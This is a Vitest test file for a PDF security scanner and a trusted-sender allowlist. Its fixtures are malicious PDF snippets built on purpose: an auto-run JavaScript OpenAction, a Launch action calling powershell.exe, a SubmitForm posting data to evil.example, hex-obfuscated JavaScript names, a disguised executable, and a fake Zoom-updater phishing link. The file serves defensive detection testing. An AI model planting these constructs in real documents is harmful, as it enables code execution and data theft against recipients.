import { describe, expect, it } from "vitest";
import { PDFDocument } from "pdf-lib";
import { createDisarmedReport, scanPdfSecurity } from "../src/lib/pdfSecurityScanner";
import {
  addTrustedEntry,
  DEFAULT_SAFETY_SETTINGS,
  loadSafetySettings,
  matchTrustedSender,
  removeTrustedDomain,
  removeTrustedEmail,
  saveSafetySettings,
} from "../src/lib/trustedSendersStore";

function asciiBytes(text: string): Uint8Array {
  return new TextEncoder().encode(text);
}

describe("pdfSecurityScanner", () => {
  it("marks a real clean pdf-lib PDF as safe with zero active threats", async () => {
    const doc = await PDFDocument.create();
    doc.addPage([612, 792]);
    const bytes = await doc.save();

    const report = scanPdfSecurity(bytes, "CleanLoanEstimate.pdf", {
      sourceLabel: "Local File",
    });

    expect(report.riskLevel).toBe("safe");
    expect(report.hasInvalidHeader).toBe(false);
    expect(report.hasActiveThreats).toBe(false);
    expect(report.findings).toEqual([]);
  });

  it("ignores harmless OpenAction page-fit view destinations", () => {
    const pdf = `%PDF-1.7
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /FitH null] >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R >> endobj
%%EOF`;

    const report = scanPdfSecurity(asciiBytes(pdf), "Disclosure.pdf");
    expect(report.riskLevel).toBe("safe");
    expect(report.findings.some((f) => f.code === "open_action")).toBe(false);
  });

  it("flags embedded JavaScript, Launch actions, EmbeddedFiles, and SubmitForm as high risk", () => {
    const pdf = `%PDF-1.7
1 0 obj << /Type /Catalog /OpenAction 4 0 R >> endobj
4 0 obj << /S /JavaScript /JS (app.alert('pwn')) >> endobj
5 0 obj << /S /Launch /F (powershell.exe) >> endobj
6 0 obj << /Type /Filespec /EF << /F 7 0 R >> >> endobj
7 0 obj << /Type /EmbeddedFile /Length 10 >> stream
payload
endstream endobj
8 0 obj << /S /SubmitForm /F (https://evil.example/collect) >> endobj
%%EOF`;

    const report = scanPdfSecurity(asciiBytes(pdf), "ZoomInvite.pdf");
    expect(report.riskLevel).toBe("high");
    expect(report.hasActiveThreats).toBe(true);
    const codes = report.findings.map((f) => f.code);
    expect(codes).toContain("javascript");
    expect(codes).toContain("launch_action");
    expect(codes).toContain("embedded_file");
    expect(codes).toContain("submit_form");
    expect(codes).toContain("open_action");
  });

  it("catches hex-escaped PDF name obfuscation like /J#53 and /Java#53cript", () => {
    const pdf = `%PDF-1.7
1 0 obj << /S /Java#53cript /J#53 (doBadThings()) >> endobj
%%EOF`;

    const report = scanPdfSecurity(asciiBytes(pdf), "Obfuscated.pdf");
    expect(report.riskLevel).toBe("high");
    expect(report.findings.some((f) => f.code === "javascript")).toBe(true);
  });

  it("blocks disguised executables and HTML smuggling with missing %PDF- header + double extensions", () => {
    const mzHeader = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
    const exeReport = scanPdfSecurity(mzHeader, "Invoice.exe.pdf");
    expect(exeReport.riskLevel).toBe("high");
    expect(exeReport.hasInvalidHeader).toBe(true);
    expect(exeReport.findings.map((f) => f.code)).toContain("double_extension");
    expect(exeReport.findings.map((f) => f.code)).toContain("invalid_header");

    const htmlReport = scanPdfSecurity(asciiBytes("<html><script>alert(1)</script></html>"), "Scan.pdf");
    expect(htmlReport.hasInvalidHeader).toBe(true);
    expect(htmlReport.riskLevel).toBe("high");
  });

  it("flags Zoom/DocuSign impersonation domains and installer links while leaving normal URLs safe", () => {
    const phishingPdf = `%PDF-1.7
1 0 obj << /Type /Action /S /URI /URI (https://zoom-meeting-updater.example.com/ZoomUpdate.dmg) >> endobj
2 0 obj << /Type /Action /S /URI /URI (https://zoom.us/j/123456789) >> endobj
%%EOF`;

    const report = scanPdfSecurity(asciiBytes(phishingPdf), "MeetingNotes.pdf");
    expect(report.riskLevel).toBe("high");
    expect(report.links).toHaveLength(2);
    expect(report.links[0].suspicious).toBe(true);
    expect(report.links[0].severity).toBe("high");
    expect(report.links[1].suspicious).toBe(false);

    const benignPdf = `%PDF-1.7
1 0 obj << /Type /Action /S /URI /URI (https://www.billegan.com/rates) >> endobj
2 0 obj << /Type /Action /S /URI /URI (https://zoom.us/j/987654) >> endobj
%%EOF`;
    const benignReport = scanPdfSecurity(asciiBytes(benignPdf), "Flyer.pdf");
    expect(benignReport.riskLevel).toBe("safe");
    expect(benignReport.hasActiveThreats).toBe(false);
    expect(benignReport.findings.some((f) => f.code === "external_uri")).toBe(true);
  });

  it("notes digital signatures and interactive AcroForms as info without raising riskLevel", () => {
    const signedPdf = `%PDF-1.7
1 0 obj << /Type /Catalog /AcroForm 2 0 R >> endobj
2 0 obj << /Fields [3 0 R] >> endobj
3 0 obj << /Type /Sig /SubFilter /adbe.pkcs7.detached /ByteRange [0 100 200 300] >> endobj
%%EOF`;

    const report = scanPdfSecurity(asciiBytes(signedPdf), "ClosingDisclosure.pdf");
    expect(report.riskLevel).toBe("safe");
    expect(report.hasDigitalSignatures).toBe(true);
    expect(report.hasInteractiveForms).toBe(true);
    expect(report.findings.map((f) => f.code)).toContain("digital_signature");
    expect(report.findings.map((f) => f.code)).toContain("interactive_form");
  });

  it("builds a clean disarmed report", () => {
    const disarmed = createDisarmedReport({ sourceLabel: "Outlook", senderEmail: "a@b.com" });
    expect(disarmed.riskLevel).toBe("safe");
    expect(disarmed.disarmed).toBe(true);
    expect(disarmed.hasActiveThreats).toBe(false);
    expect(disarmed.provenance?.senderEmail).toBe("a@b.com");
  });
});

describe("trustedSendersStore", () => {
  it("normalizes and matches exact emails, exact domains, and subdomains", () => {
    let settings = { ...DEFAULT_SAFETY_SETTINGS };
    const r1 = addTrustedEntry(settings, " Closer@TitleCo.COM ");
    expect(r1.kind).toBe("email");
    expect(r1.added).toBe("closer@titleco.com");
    settings = r1.settings;

    const r2 = addTrustedEntry(settings, "@PremierLender.com");
    expect(r2.kind).toBe("domain");
    expect(r2.added).toBe("@premierlender.com");
    settings = r2.settings;

    expect(matchTrustedSender(settings, "closer@titleco.com")).toEqual({
      trusted: true,
      matchType: "email",
      ruleLabel: "closer@titleco.com",
    });
    expect(matchTrustedSender(settings, "uw@mail.premierlender.com")).toEqual({
      trusted: true,
      matchType: "domain",
      ruleLabel: "@premierlender.com",
    });
    expect(matchTrustedSender(settings, "scammer@evil.com")).toEqual({
      trusted: false,
    });

    settings = removeTrustedEmail(settings, "closer@titleco.com");
    settings = removeTrustedDomain(settings, "premierlender.com");
    expect(matchTrustedSender(settings, "closer@titleco.com").trusted).toBe(false);
    expect(matchTrustedSender(settings, "uw@premierlender.com").trusted).toBe(false);
  });

  it("persists and reloads safety settings cleanly", () => {
    const mem = new Map<string, string>();
    const fakeStorage = {
      getItem: (k: string) => mem.get(k) ?? null,
      setItem: (k: string, v: string) => {
        mem.set(k, v);
      },
    };
    const next = addTrustedEntry(
      { ...DEFAULT_SAFETY_SETTINGS, quarantineHighRisk: false },
      "processor@eganfinancialgroup.com"
    ).settings;
    saveSafetySettings(next, fakeStorage);

    const reloaded = loadSafetySettings(fakeStorage);
    expect(reloaded.quarantineHighRisk).toBe(false);
    expect(reloaded.verificationEnabled).toBe(true);
    expect(reloaded.trustedEmails).toEqual(["processor@eganfinancialgroup.com"]);
  });
});
